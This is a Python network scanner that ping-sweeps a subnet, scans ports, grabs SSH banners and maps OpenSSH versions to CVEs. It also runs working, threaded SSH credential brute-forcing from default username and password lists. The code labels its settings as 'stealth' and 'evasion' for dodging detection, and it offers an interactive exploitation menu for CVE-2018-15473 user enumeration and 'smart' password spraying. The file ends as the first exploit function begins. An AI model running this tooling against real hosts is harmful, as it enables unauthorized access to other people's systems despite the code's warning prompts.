import socket
import struct
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
import ipaddress
import subprocess
import re

# Try to import paramiko for SSH testing
try:
    import paramiko
    SSH_AVAILABLE = True
except ImportError:
    SSH_AVAILABLE = False

# Import configuration
try:
    from config import (
        DEFAULT_PORTS, SSH_CONFIG, NETWORK_CONFIG, SERVICE_PORTS,
        COMMON_PASSWORDS, COMMON_USERNAMES, VULNERABLE_SSH_VERSIONS,
        FTP_CONFIG, HTTP_CONFIG, DB_CONFIG, SMB_CONFIG, TELNET_CONFIG,
        EVASION_CONFIG
    )
except ImportError:
    # Fallback configuration if config.py is not available
    DEFAULT_PORTS = {
        'basic': [22, 80, 443, 8080],
        'common': [22, 80, 443, 8080, 21, 23, 25, 53, 110, 143, 993, 995],
        'extended': [21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 8080, 3389, 5432, 3306, 445, 139, 6379, 9200, 27017]
    }
    SSH_CONFIG = {'max_credential_attempts': 50, 'connection_timeout': 3, 'max_workers': 5}
    NETWORK_CONFIG = {'ping_timeout': 1, 'max_ping_workers': 100, 'progress_interval': 50}
    SERVICE_PORTS = {21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS", 80: "HTTP",
                    110: "POP3", 143: "IMAP", 443: "HTTPS", 993: "IMAPS", 995: "POP3S",
                    8080: "HTTP-Alt", 3389: "RDP", 5432: "PostgreSQL", 3306: "MySQL",
                    445: "SMB", 139: "NetBIOS", 6379: "Redis", 9200: "Elasticsearch", 27017: "MongoDB"}
    COMMON_PASSWORDS = ['admin', 'password', '123456', 'root', 'pass', 'test']
    COMMON_USERNAMES = ['root', 'admin', 'user', 'test', 'guest']
    VULNERABLE_SSH_VERSIONS = ["7.4", "6.6", "5.3"]
    FTP_CONFIG = {'timeout': 10}
    HTTP_CONFIG = {'timeout': 10}
    DB_CONFIG = {}
    SMB_CONFIG = {'timeout': 10}
    TELNET_CONFIG = {'timeout': 10}
    EVASION_CONFIG = {'enable_adaptive_delays': True, 'max_delay_seconds': 30, 'stealth_mode_default': True}

class NetworkScanner:
    def __init__(self):
        self.active_hosts = []
        # Use configuration values
        self.common_passwords = COMMON_PASSWORDS
        self.common_usernames = COMMON_USERNAMES
        # Findings accumulator for service checks
        self.service_findings = {}
        # Evasion tracking
        self.host_evasion_data = {}  # Track per-host evasion metrics
        self.global_delay_multiplier = 1.0

    def get_local_ip(self):
        """
        Get the actual LAN IP (not 127.0.0.1).
        Uses a UDP socket to determine the interface IP.
        """
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            # Doesn't actually send data to 8.8.8.8, just uses routing table
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
        finally:
            s.close()
        return local_ip

    def get_network_info_alternative(self, ip):
        """
        Alternative method using netifaces library (if available).
        Install with: pip install netifaces
        """
        try:
            import netifaces
            
            # Get all network interfaces
            for interface in netifaces.interfaces():
                addrs = netifaces.ifaddresses(interface)
                if netifaces.AF_INET in addrs:
                    for addr_info in addrs[netifaces.AF_INET]:
                        if addr_info['addr'] == ip:
                            netmask = addr_info['netmask']
                            # Convert netmask to CIDR
                            netmask_int = struct.unpack("!I", socket.inet_aton(netmask))[0]
                            cidr = bin(netmask_int).count('1')
                            return cidr
        except ImportError:
            pass  # netifaces not available, fall back to system commands
        except Exception as e:
            print(f"Error using netifaces: {e}")
        
        return None

    def get_network_info(self, ip):
        """
        Get network interface information for the given IP address.
        Returns the network range in CIDR notation.
        """
        try:
            if sys.platform == "darwin":  # macOS
                result = subprocess.run(["ifconfig"], capture_output=True, text=True)
                output = result.stdout
                
                # Find the interface with our IP
                lines = output.split('\n')
                for line in lines:
                    if ip in line and 'inet ' in line:
                        # Extract netmask using regex
                        netmask_match = re.search(r'netmask\s+(0x[a-fA-F0-9]+)', line)
                        if netmask_match:
                            # Convert hex netmask to CIDR
                            hex_netmask = netmask_match.group(1)
                            netmask_int = int(hex_netmask, 16)
                            cidr = bin(netmask_int).count('1')
                            return cidr
                        
                        # Alternative: look for dotted decimal netmask
                        netmask_match = re.search(r'netmask\s+(\d+\.\d+\.\d+\.\d+)', line)
                        if netmask_match:
                            netmask = netmask_match.group(1)
                            netmask_int = struct.unpack("!I", socket.inet_aton(netmask))[0]
                            cidr = bin(netmask_int).count('1')
                            return cidr
            
            elif sys.platform.startswith("linux"):
                # For Linux systems
                result = subprocess.run(["ip", "route", "show"], capture_output=True, text=True)
                for line in result.stdout.split('\n'):
                    if ip in line and "/" in line:
                        # Extract CIDR from route output
                        match = re.search(r'(\d+\.\d+\.\d+\.\d+)/(\d+)', line)
                        if match:
                            return int(match.group(2))
            
            elif sys.platform.startswith("win"):
                # For Windows systems
                result = subprocess.run(["ipconfig", "/all"], capture_output=True, text=True, shell=True)
                output = result.stdout
                # Windows parsing would be more complex - implement if needed
                pass
                
        except Exception as e:
            print(f"Error detecting network info: {e}")
        
        # Fallback to /24 if detection fails
        print("Could not detect subnet mask, defaulting to /24")
        return 24

    def discover_network_range(self):
        """
        Discover the network range using local IP and automatically detected subnet mask.
        """
        local_ip = self.get_local_ip()
        
        # Try alternative method first (netifaces), then fall back to system commands
        cidr = self.get_network_info_alternative(local_ip)
        if cidr is None:
            cidr = self.get_network_info(local_ip)
        
        # Create network object and get network address
        ip_obj = ipaddress.IPv4Interface(f"{local_ip}/{cidr}")
        network = ip_obj.network
        
        print(f"Local IP: {local_ip}")
        print(f"Detected subnet mask: /{cidr}")
        print(f"Network address: {network}")
        
        return str(network)

    def ping_sweep(self, network, max_hosts=None, progress=True):
        """Ping sweep with optional host limiting and progress reporting."""
        net = ipaddress.ip_network(network, strict=False)
        hosts = list(net.hosts())
        
        if max_hosts and max_hosts < len(hosts):
            hosts = hosts[:max_hosts]
            print(f"Limiting scan to first {max_hosts} hosts")
        
        total_hosts = len(hosts)
        print(f"Scanning {total_hosts} hosts in network {network}...")
        
        found = []
        lock = threading.Lock()
        completed = 0

        def worker(ip):
            nonlocal completed
            ip = str(ip)
            if sys.platform.startswith("win"):
                cmd = ["ping", "-n", "1", "-w", "1000", ip]
            else:
                cmd = ["ping", "-c", "1", "-W", "1", ip]

            try:
                result = subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                if result.returncode == 0:
                    with lock:
                        found.append(ip)
                        print(f"[+] Host active: {ip}")
            except Exception as e:
                print(f"Error pinging {ip}: {e}")
            
            with lock:
                completed += 1
                if progress and completed % 50 == 0:  # Progress every 50 hosts
                    percent = (completed / total_hosts) * 100
                    print(f"Progress: {completed}/{total_hosts} ({percent:.1f}%) - Found: {len(found)}")
        
        max_workers = min(100, total_hosts)  # Don't use more workers than hosts
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = [executor.submit(worker, ip) for ip in hosts]
            for _ in as_completed(futures):
                pass

        self.active_hosts.extend(found)
        return found
    
    def scan_ports(self, host, ports=[22, 80, 443, 8080], timeout=1):
        """
        Scan specified ports on a host to check if they are open.
        
        Args:
            host (str): IP address to scan
            ports (list): List of ports to scan (default: common ports)
            timeout (int): Connection timeout in seconds
            
        Returns:
            dict: Dictionary with host as key and list of open ports as value
        """
        open_ports = []
        
        for port in ports:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            
            try:
                # Attempt to connect to the port
                result = sock.connect_ex((host, port))
                if result == 0:
                    open_ports.append(port)
                    print(f"[+] {host}:{port} - OPEN")
                sock.close()
            except socket.gaierror:
                # Could not resolve hostname
                print(f"[-] Could not resolve {host}")
                sock.close()
                break
            except Exception as e:
                # Other connection errors
                sock.close()
                continue
        
        return {host: open_ports}
    
    def scan_all_hosts_ports(self, hosts=None, ports=None):
        """
        Scan ports on all active hosts or a specified list of hosts.
        
        Args:
            hosts (list): List of hosts to scan (if None, uses self.active_hosts)
            ports (list): List of ports to scan (if None, uses common ports from config)
            
        Returns:
            dict: Dictionary with results for each host
        """
        if hosts is None:
            hosts = self.active_hosts
            
        if ports is None:
            ports = DEFAULT_PORTS['common']
        
        if not hosts:
            print("No hosts to scan. Run ping_sweep first.")
            return {}
        
        print(f"\nScanning ports on {len(hosts)} hosts...")
        print(f"Ports to scan: {ports}")
        
        all_results = {}
        
        for i, host in enumerate(hosts, 1):
            print(f"\n[{i}/{len(hosts)}] Scanning {host}...")
            result = self.scan_ports(host, ports)
            all_results.update(result)
            
            # Show summary for this host
            open_ports = result[host]
            if open_ports:
                print(f"    -> {len(open_ports)} open ports found: {open_ports}")
            else:
                print(f"    -> No open ports found")
        
        return all_results
    
    def get_service_info(self, port):
        """
        Get common service information for a given port.
        
        Args:
            port (int): Port number
            
        Returns:
            str: Common service name for the port
        """
        return SERVICE_PORTS.get(port, "Unknown")
    
    def print_scan_summary(self, results):
        """
        Print a formatted summary of the port scan results.
        
        Args:
            results (dict): Results from scan_all_hosts_ports
        """
        print("\n" + "="*60)
        print("PORT SCAN SUMMARY")
        print("="*60)
        
        hosts_with_open_ports = {host: ports for host, ports in results.items() if ports}
        
        if not hosts_with_open_ports:
            print("No open ports found on any host.")
            return
        
        for host, ports in hosts_with_open_ports.items():
            print(f"\nHost: {host}")
            print("-" * 30)
            for port in sorted(ports):
                service = self.get_service_info(port)
                print(f"  Port {port:>5} - {service}")
        
        print(f"\nTotal hosts with open ports: {len(hosts_with_open_ports)}")
        total_open_ports = sum(len(ports) for ports in hosts_with_open_ports.values())
        print(f"Total open ports found: {total_open_ports}")
    
    def banner_grab(self, host, port=22, timeout=5):
        """
        Grab SSH banner to identify version and software.
        """
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((host, port))
            
            # SSH servers send banner immediately upon connection
            banner = sock.recv(1024).decode('utf-8').strip()
            sock.close()
            
            return banner
        except Exception as e:
            return f"Error: {str(e)}"

    def test_ssh_connection(self, host, username, password, port=22, timeout=None, stealth_mode=True):
        """
        Test a single SSH connection attempt with advanced evasion techniques.
        """
        if not SSH_AVAILABLE:
            return False
            
        if timeout is None:
            timeout = SSH_CONFIG.get('connection_timeout', 10)  # Increased timeout
            
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            # Advanced evasion: Use different connection parameters
            connect_kwargs = {
                'hostname': host,
                'port': port,
                'username': username,
                'password': password,
                'timeout': timeout,
                'allow_agent': False,
                'look_for_keys': False,
                'compress': False,  # Disable compression to avoid detection patterns
                'banner_timeout': 30,  # Longer banner timeout
                'auth_timeout': 30,    # Longer auth timeout
            }
            
            if stealth_mode:
                # Add randomized connection parameters for stealth
                import random
                connect_kwargs.update({
                    'gss_auth': False,
                    'gss_kex': False,
                    'disabled_algorithms': {
                        'kex': ['diffie-hellman-group1-sha1'],  # Avoid weak algorithms
                    }
                })
            
            client.connect(**connect_kwargs)
            
            # If we get here, authentication succeeded
            client.close()
            return True
            
        except paramiko.AuthenticationException:
            try:
                client.close()
            except:
                pass
            return False  # Authentication failed (expected)
        except paramiko.SSHException as e:
            try:
                client.close()
            except:
                pass
            if "Authentication failed" in str(e):
                return False
            elif "Invalid packet blocking" in str(e):
                print(f"🛡️  IDS/IPS detected blocking connections to {host}")
                return 'blocked'
            elif "Error reading SSH protocol banner" in str(e):
                print(f"⚠️  Banner timeout on {host} - target may be rate limiting")
                return 'timeout'
            else:
                print(f"SSH Error for {host}: {e}")
                return False
        except socket.timeout:
            try:
                client.close()
            except:
                pass
            print(f"⏰ Connection timeout to {host} - target may be blocking")
            return 'timeout'
        except Exception as e:
            try:
                client.close()
            except:
                pass
            if "timed out" in str(e).lower():
                print(f"⏰ Connection timeout to {host} - implementing evasive delay")
                return 'timeout'
            print(f"Connection error to {host}: {e}")
            return False

    def brute_force_test(self, host, port=22, max_workers=None):
        """
        Test common username/password combinations.
        LIMITED TO PREVENT ACCOUNT LOCKOUTS!
        """
        print(f"\n🔍 Testing weak credentials on {host}:{port}")
        print("⚠️  Using limited attempts to prevent account lockouts")
        
        if max_workers is None:
            max_workers = SSH_CONFIG.get('max_workers', 5)
            
        found_credentials = []
        max_attempts = SSH_CONFIG.get('max_credential_attempts', 50)
        
        # Create combinations (limit to prevent excessive attempts)
        combinations = []
        for username in self.common_usernames[:10]:  # Limit usernames
            for password in self.common_passwords[:5]:  # Limit passwords per user
                combinations.append((username, password))
                if len(combinations) >= max_attempts:
                    break
            if len(combinations) >= max_attempts:
                break
        
        def test_cred(combo):
            username, password = combo
            if self.test_ssh_connection(host, username, password, port):
                found_credentials.append((username, password))
                print(f"🚨 WEAK CREDENTIALS FOUND: {username}:{password}")
                return True
            return False
        
        print(f"Testing {len(combinations)} combinations...")
        
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = [executor.submit(test_cred, combo) for combo in combinations]
            
            for i, future in enumerate(futures, 1):
                future.result()
                if i % 10 == 0:
                    print(f"Progress: {i}/{len(combinations)}")
                
                # Small delay to be respectful to the target
                time.sleep(SSH_CONFIG.get('delay_between_attempts', 0.1))
        
        return found_credentials

    def check_ssh_config(self, host, port=22):
        """
        Check SSH configuration for security issues.
        """
        print(f"\n🔧 Checking SSH configuration on {host}:{port}")
        
        if not SSH_AVAILABLE:
            print("Paramiko not available - skipping configuration check")
            return
            
        try:
            # Connect and check supported authentication methods
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            # Try to connect with invalid credentials to see auth methods
            try:
                client.connect(
                    hostname=host,
                    port=port,
                    username="nonexistent_user_12345",
                    password="invalid_password_12345",
                    timeout=5,
                    allow_agent=False,
                    look_for_keys=False
                )
            except paramiko.AuthenticationException as e:
                # This is expected - we want to see the allowed auth methods
                auth_methods = str(e)
                print(f"Authentication methods: {auth_methods}")
                
                if "password" in auth_methods.lower():
                    print("⚠️  Password authentication is enabled")
                if "publickey" in auth_methods.lower():
                    print("✅ Public key authentication is supported")
                if "keyboard-interactive" in auth_methods.lower():
                    print("ℹ️  Keyboard-interactive authentication is supported")
                    
            client.close()
            
        except Exception as e:
            print(f"Error checking SSH config: {e}")

    def ssh_security_scan(self, host, port=22):
        """
        Perform a comprehensive SSH security scan.
        """
        print(f"\n{'='*60}")
        print(f"SSH SECURITY SCAN: {host}:{port}")
        print(f"{'='*60}")
        
        # 1. Banner grabbing
        print(f"\n🏷️  Banner Information:")
        banner = self.banner_grab(host, port)
        print(f"SSH Banner: {banner}")
        
        if "OpenSSH" in banner:
            # Extract version if possible
            try:
                version_part = banner.split()[0].split("_")[1]
                print(f"OpenSSH Version: {version_part}")
                
                # Check for known vulnerable versions
                for vuln_ver in VULNERABLE_SSH_VERSIONS:
                    if vuln_ver in version_part:
                        print(f"⚠️  Potentially vulnerable version detected!")
            except:
                pass
        
        # 2. Vulnerability analysis first (before intrusive testing)
        print(f"\n🔍 Analyzing SSH vulnerabilities...")
        vuln_analysis = self.analyze_ssh_vulnerabilities_for_host(host, banner)
        
        # 3. Configuration check
        self.check_ssh_config(host, port)
        
        # 4. Weak credential testing
        credentials_found = self.brute_force_test(host, port)
        
        # 5. Summary
        print(f"\n📊 SCAN SUMMARY for {host}:{port}")
        print("-" * 40)
        if credentials_found:
            print("🚨 SECURITY ISSUES FOUND:")
            for username, password in credentials_found:
                print(f"   - Weak credentials: {username}:{password}")
        else:
            print("✅ No weak credentials found in limited test")
        
        print(f"\n💡 RECOMMENDATIONS:")
        print("   - Use strong, unique passwords")
        print("   - Enable SSH key-based authentication")
        print("   - Disable password authentication if possible")
        print("   - Implement fail2ban or similar protection")
        print("   - Keep SSH software updated")
        print("   - Consider changing default SSH port")
        
        return {
            'host': host,
            'banner': banner,
            'weak_credentials': credentials_found,
            'vulnerability_analysis': vuln_analysis
        }
    
    def analyze_ssh_vulnerabilities_for_host(self, host, banner):
        """
        Analyze SSH vulnerabilities for a specific host and offer exploitation.
        
        Args:
            host (str): Target host
            banner (str): SSH banner
            
        Returns:
            dict: Vulnerability analysis results
        """
        result = self.analyze_ssh_vulnerabilities(banner)
        
        # If vulnerabilities found, offer exploitation options
        if result.get('vulnerability_info') and result['risk_level'] in ['High', 'Critical']:
            print(f"\n{'='*50}")
            print(f"🎯 EXPLOITATION AVAILABLE")
            print(f"{'='*50}")
            print(f"🚨 This system has exploitable vulnerabilities!")
            print(f"🔧 Automated exploitation tools are available for testing.")
            
            offer_exploit = input(f"\n❓ Would you like to see exploitation options? (yes/no): ").lower().strip()
            if offer_exploit == 'yes':
                ssh_info = result.get('ssh_info', {})
                vuln_info = result.get('vulnerability_info', {})
                exploited = self.show_exploitation_menu(host, vuln_info, ssh_info)
                result['exploited'] = exploited
        
        return result
    
    def analyze_ssh_vulnerabilities(self, banner):
        """
        Analyze SSH banner for known vulnerabilities.
        
        Args:
            banner (str): SSH banner string
            
        Returns:
            dict: Vulnerability analysis results
        """
        if "Error:" in banner:
            return {'error': 'Could not retrieve banner'}
            
        # Parse SSH version from banner
        ssh_info = self.parse_ssh_banner(banner)
        if not ssh_info:
            return {'error': 'Could not parse SSH version'}
            
        # Check for vulnerabilities
        vuln_info = self.check_ssh_vulnerabilities(ssh_info)
        
        result = {
            'ssh_info': ssh_info,
            'vulnerability_info': vuln_info,
            'risk_level': vuln_info.get('risk', 'Unknown') if vuln_info else 'Low'
        }
        
        # Display vulnerability analysis
        self.display_vulnerability_analysis(result)
        
        return result
    
    def parse_ssh_banner(self, banner):
        """
        Parse SSH banner to extract version and software information.
        
        Args:
            banner (str): SSH banner string
            
        Returns:
            dict: Parsed SSH information
        """
        import re
        
        # Common SSH banner format: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1
        match = re.match(r'SSH-(\d+\.\d+)-(.+)', banner.strip())
        
        if not match:
            return None
            
        protocol_version = match.group(1)
        software_string = match.group(2)
        
        # Parse OpenSSH version
        openssh_match = re.search(r'OpenSSH_(\d+\.\d+)(?:p(\d+))?', software_string)
        
        info = {
            'protocol': protocol_version,
            'software_string': software_string,
            'raw_banner': banner
        }
        
        if openssh_match:
            version = openssh_match.group(1)
            patch = openssh_match.group(2) if openssh_match.group(2) else ""
            
            info.update({
                'software': 'OpenSSH',
                'version': version,
                'patch_level': patch,
                'full_version': f"{version}p{patch}" if patch else version
            })
            
            # Extract OS information
            os_match = re.search(r'OpenSSH_[\d.p]+\s+(.+)', software_string)
            if os_match:
                info['os_info'] = os_match.group(1)
                
        return info
    
    def check_ssh_vulnerabilities(self, ssh_info):
        """
        Check if SSH version has known vulnerabilities.
        
        Args:
            ssh_info (dict): Parsed SSH information
            
        Returns:
            dict: Vulnerability information or None
        """
        if ssh_info.get('software') != 'OpenSSH':
            return None
            
        version = ssh_info.get('version')
        if not version:
            return None
            
        # Known SSH vulnerabilities database
        vulnerabilities = {
            "9.3": {
                "status": "Current", 
                "vulnerabilities": [],
                "risk": "Low",
                "description": "Current version with latest security patches"
            },
            "8.9": {
                "status": "Supported",
                "vulnerabilities": [],
                "risk": "Low",
                "description": "Supported version with good security"
            },
            "8.8": {
                "status": "Supported",
                "vulnerabilities": [],
                "risk": "Low",
                "description": "Supported version with good security"
            },
            "8.0": {
                "status": "Older",
                "vulnerabilities": [
                    "CVE-2021-41617: Potential information disclosure"
                ],
                "risk": "Medium",
                "description": "Older version with minor vulnerabilities"
            },
            "7.4": {
                "status": "Vulnerable",
                "vulnerabilities": [
                    "CVE-2018-15473: User enumeration via timing attack",
                    "CVE-2018-20685: scp client command injection",
                    "CVE-2019-6109: Missing character encoding in progress display",
                    "CVE-2019-6111: scp client spoofing attack"
                ],
                "risk": "High",
                "description": "Multiple serious vulnerabilities present",
                "exploitation": {
                    "user_enum": {
                        "description": "Username enumeration via timing attack",
                        "tool": "nmap --script ssh-user-enum",
                        "method": "Timing-based username enumeration",
                        "impact": "Allows attackers to identify valid usernames"
                    }
                }
            },
            "6.6": {
                "status": "Vulnerable",
                "vulnerabilities": [
                    "CVE-2016-0777: Information leak in roaming code",
                    "CVE-2016-0778: Buffer overflow in roaming code",
                    "CVE-2015-5600: MaxAuthTries limit bypass"
                ],
                "risk": "Critical",
                "description": "Critical vulnerabilities requiring immediate attention",
                "exploitation": {
                    "info_leak": {
                        "description": "Information disclosure via roaming",
                        "method": "Client-side roaming vulnerability",
                        "impact": "Can leak private keys and sensitive data"
                    }
                }
            },
            "5.3": {
                "status": "Critical",
                "vulnerabilities": [
                    "CVE-2010-4478: Plaintext recovery attack",
                    "CVE-2010-5107: OSCP verification bypass",
                    "Multiple legacy vulnerabilities"
                ],
                "risk": "Critical",
                "description": "Legacy version with multiple critical vulnerabilities",
                "exploitation": {
                    "multiple": {
                        "description": "Multiple critical vulnerabilities",
                        "method": "Various attack vectors available",
                        "impact": "Full system compromise possible"
                    }
                }
            }
        }
        
        # Check for exact version match first
        if version in vulnerabilities:
            return vulnerabilities[version]
            
        # Check for version ranges for older versions
        try:
            version_float = float(version)
            
            # Find vulnerabilities for older versions
            for vuln_version, vuln_data in vulnerabilities.items():
                try:
                    if version_float <= float(vuln_version) and vuln_data['risk'] in ['High', 'Critical']:
                        return vuln_data
                except ValueError:
                    continue
        except ValueError:
            pass
                
        return None
    
    def display_vulnerability_analysis(self, analysis):
        """
        Display SSH vulnerability analysis results.
        
        Args:
            analysis (dict): Vulnerability analysis results
        """
        ssh_info = analysis.get('ssh_info', {})
        vuln_info = analysis.get('vulnerability_info')
        risk_level = analysis.get('risk_level', 'Unknown')
        
        print(f"\n{'='*50}")
        print(f"🔍 SSH VULNERABILITY ANALYSIS")
        print(f"{'='*50}")
        
        # Display SSH information
        print(f"\n📋 SSH Information:")
        print(f"   Protocol: SSH {ssh_info.get('protocol', 'Unknown')}")
        print(f"   Software: {ssh_info.get('software', 'Unknown')}")
        print(f"   Version: {ssh_info.get('version', 'Unknown')}")
        if ssh_info.get('patch_level'):
            print(f"   Patch Level: p{ssh_info.get('patch_level')}")
        if ssh_info.get('os_info'):
            print(f"   OS Info: {ssh_info.get('os_info')}")
            
        # Risk level with emoji
        risk_emoji = {
            'Low': '🟢',
            'Medium': '🟡', 
            'High': '🟠',
            'Critical': '🔴',
            'Unknown': '⚪'
        }
        
        emoji = risk_emoji.get(risk_level, '⚪')
        print(f"\n{emoji} Risk Level: {risk_level}")
        
        if vuln_info:
            print(f"   Status: {vuln_info.get('status', 'Unknown')}")
            print(f"   Description: {vuln_info.get('description', 'N/A')}")
            
            # Display vulnerabilities
            vulnerabilities = vuln_info.get('vulnerabilities', [])
            if vulnerabilities:
                print(f"\n🚨 Known Vulnerabilities:")
                for i, vuln in enumerate(vulnerabilities, 1):
                    print(f"   {i}. {vuln}")
                    
            # Display exploitation info
            exploitation = vuln_info.get('exploitation', {})
            if exploitation:
                print(f"\n⚠️  Exploitation Vectors (Educational):")
                for attack_type, attack_info in exploitation.items():
                    print(f"   📍 {attack_type.upper()}:")
                    print(f"      Description: {attack_info.get('description', 'N/A')}")
                    print(f"      Impact: {attack_info.get('impact', 'N/A')}")
                    if 'tool' in attack_info:
                        print(f"      Tool: {attack_info['tool']}")
                        
            # Remediation advice
            self.show_ssh_remediation_advice(risk_level, ssh_info)
        else:
            print(f"\n✅ No known critical vulnerabilities for this version")
            print(f"💡 Ensure version is up to date and properly configured")
    
    def show_ssh_remediation_advice(self, risk_level, ssh_info):
        """
        Show remediation advice based on risk level.
        
        Args:
            risk_level (str): Risk level (Low, Medium, High, Critical)
            ssh_info (dict): SSH information
        """
        print(f"\n🛠️  Remediation Recommendations:")
        
        if risk_level in ['High', 'Critical']:
            print(f"\n🚨 URGENT ACTION REQUIRED:")
            print(f"   1. Update SSH to OpenSSH 8.8+ immediately")
            print(f"   2. Monitor SSH logs for suspicious activity")
            print(f"   3. Consider temporarily restricting SSH access")
            print(f"   4. Implement network-level access controls")
            
        print(f"\n🔧 SSH Hardening Checklist:")
        print(f"   ✓ Update to latest OpenSSH version (8.8+ recommended)")
        print(f"   ✓ Disable password authentication (use SSH keys only)")
        print(f"   ✓ Change default SSH port (e.g., 2222)")
        print(f"   ✓ Disable root login (PermitRootLogin no)")
        print(f"   ✓ Implement fail2ban for brute force protection")
        print(f"   ✓ Use AllowUsers/AllowGroups for access control")
        print(f"   ✓ Enable detailed SSH logging")
        print(f"   ✓ Use strong ciphers and key exchange algorithms")
        
        if risk_level == 'Critical':
            print(f"\n⚠️  CRITICAL: Consider isolating this system until patched!")
    
    def show_exploitation_menu(self, host, vuln_info, ssh_info):
        """
        Show exploitation options for vulnerable SSH services.
        
        Args:
            host (str): Target host IP
            vuln_info (dict): Vulnerability information
            ssh_info (dict): SSH service information
        """
        if not vuln_info or vuln_info.get('risk') not in ['High', 'Critical']:
            return False
            
        print(f"\n{'='*60}")
        print(f"🎯 EXPLOITATION OPTIONS for {host}")
        print(f"{'='*60}")
        print(f"⚠️  WARNING: Only use on systems you own or have explicit permission!")
        print(f"⚠️  Unauthorized access to computer systems is illegal!")
        
        version = ssh_info.get('version', 'Unknown')
        available_exploits = []
        
        # CVE-2018-15473: User enumeration for OpenSSH 7.4
        if version == "7.4":
            available_exploits.extend([
                {
                    'id': 'cve_2018_15473_timing',
                    'name': 'CVE-2018-15473: SSH User Enumeration (Timing)',
                    'description': 'Enumerate valid usernames via timing attack',
                    'risk': 'Medium',
                    'stealth': 'High'
                },
                {
                    'id': 'cve_2018_15473_advanced',
                    'name': 'CVE-2018-15473: Advanced SSH User Enumeration',
                    'description': 'Multi-method user enumeration with connection analysis',
                    'risk': 'Medium',
                    'stealth': 'High'
                },
                {
                    'id': 'ssh_bruteforce_smart',
                    'name': 'Smart SSH Brute Force Attack',
                    'description': 'Intelligent password spraying with evasion techniques',
                    'risk': 'High',
                    'stealth': 'Medium'
                }
            ])
        
        # Legacy vulnerabilities for older versions
        if version in ["6.6", "5.3"] or (version and float(version) < 7.0):
            available_exploits.append({
                'id': 'legacy_scan',
                'name': 'Legacy SSH Vulnerability Scan',
                'description': 'Comprehensive scan for older SSH vulnerabilities',
                'risk': 'High',
                'stealth': 'Medium'
            })
        
        if not available_exploits:
            print(f"\n❌ No automated exploits available for OpenSSH {version}")
            print(f"💡 Consider manual testing or updating vulnerability database")
            return False
        
        print(f"\n🔧 Available Exploits:")
        for i, exploit in enumerate(available_exploits, 1):
            risk_color = {'Low': '🟢', 'Medium': '🟡', 'High': '🔴'}
            stealth_color = {'Low': '🔴', 'Medium': '🟡', 'High': '🟢'}
            print(f"   {i}. {exploit['name']}")
            print(f"      Description: {exploit['description']}")
            print(f"      Risk: {risk_color.get(exploit['risk'], '⚪')} {exploit['risk']}")
            print(f"      Stealth: {stealth_color.get(exploit['stealth'], '⚪')} {exploit['stealth']}")
            print()
        
        print(f"   0. Return to main menu")
        
        try:
            choice = input(f"\n🎯 Select exploit to run (0-{len(available_exploits)}): ").strip()
            choice_num = int(choice)
            
            if choice_num == 0:
                return False
            elif 1 <= choice_num <= len(available_exploits):
                selected_exploit = available_exploits[choice_num - 1]
                return self.confirm_and_execute_exploit(host, selected_exploit, ssh_info)
            else:
                print(f"❌ Invalid choice. Please select 0-{len(available_exploits)}")
                return False
        except (ValueError, KeyboardInterrupt):
            print(f"\n❌ Invalid input or cancelled by user")
            return False
    
    def confirm_and_execute_exploit(self, host, exploit, ssh_info):
        """
        Confirm and execute the selected exploit.
        
        Args:
            host (str): Target host
            exploit (dict): Exploit information
            ssh_info (dict): SSH service information
            
        Returns:
            bool: True if exploit was executed, False otherwise
        """
        print(f"\n{'='*60}")
        print(f"🚨 EXPLOIT CONFIRMATION")
        print(f"{'='*60}")
        print(f"Target: {host}")
        print(f"Exploit: {exploit['name']}")
        print(f"Description: {exploit['description']}")
        print(f"Risk Level: {exploit['risk']}")
        
        print(f"\n⚠️  LEGAL WARNING:")
        print(f"   • This action may be logged by the target system")
        print(f"   • Only proceed if you OWN this system or have EXPLICIT permission")
        print(f"   • Unauthorized access is illegal and may result in criminal charges")
        print(f"   • You are responsible for any consequences of this action")
        
        print(f"\n🔍 Pre-Exploit Checklist:")
        print(f"   [ ] I own this system OR have written authorization")
        print(f"   [ ] I understand this may be logged and detected")
        print(f"   [ ] I accept full responsibility for this action")
        print(f"   [ ] This is for legitimate security testing only")
        
        confirm1 = input(f"\n❓ Do you meet ALL the above requirements? (yes/no): ").lower().strip()
        if confirm1 != 'yes':
            print(f"❌ Exploit cancelled - requirements not met")
            return False
        
        confirm2 = input(f"\n❓ Type 'EXECUTE' to confirm you want to run this exploit: ").strip()
        if confirm2 != 'EXECUTE':
            print(f"❌ Exploit cancelled - confirmation not provided")
            return False
        
        print(f"\n🚀 Executing exploit: {exploit['name']}")
        print(f"📡 Target: {host}")
        print(f"{'-'*60}")
        
        # Execute the appropriate exploit
        if exploit['id'] == 'cve_2018_15473_timing':
            return self.exploit_cve_2018_15473(host, ssh_info)
        elif exploit['id'] == 'cve_2018_15473_advanced':
            return self.exploit_cve_2018_15473_advanced(host, ssh_info)
        elif exploit['id'] == 'ssh_bruteforce_smart':
            return self.exploit_ssh_bruteforce_smart(host, ssh_info)
        elif exploit['id'] == 'legacy_scan':
            return self.exploit_legacy_ssh_scan(host, ssh_info)
        else:
            print(f"❌ Exploit module not implemented: {exploit['id']}")
            return False
    
    def exploit_cve_2018_15473(self, host, ssh_info):
        """
        Exploit CVE-2018-15473: SSH User Enumeration via Timing Attack.
        
        Args:
            host (str): Target host
            ssh_info (dict): SSH service information
            
        Returns:
            bool: True if exploit completed successfully
        """
        print(f"🔍 CVE-2018-15473: SSH User Enumeration Attack")
        print(f"Target: {host} (OpenSSH {ssh_info.get('version', 'Unknown')})")
        print(f"Method: Timing-based username enumeration")
        
        if not SSH_AVAILABLE:
            print(f"❌ Paramiko not available - cannot execute SSH-based exploits")
            return False
        
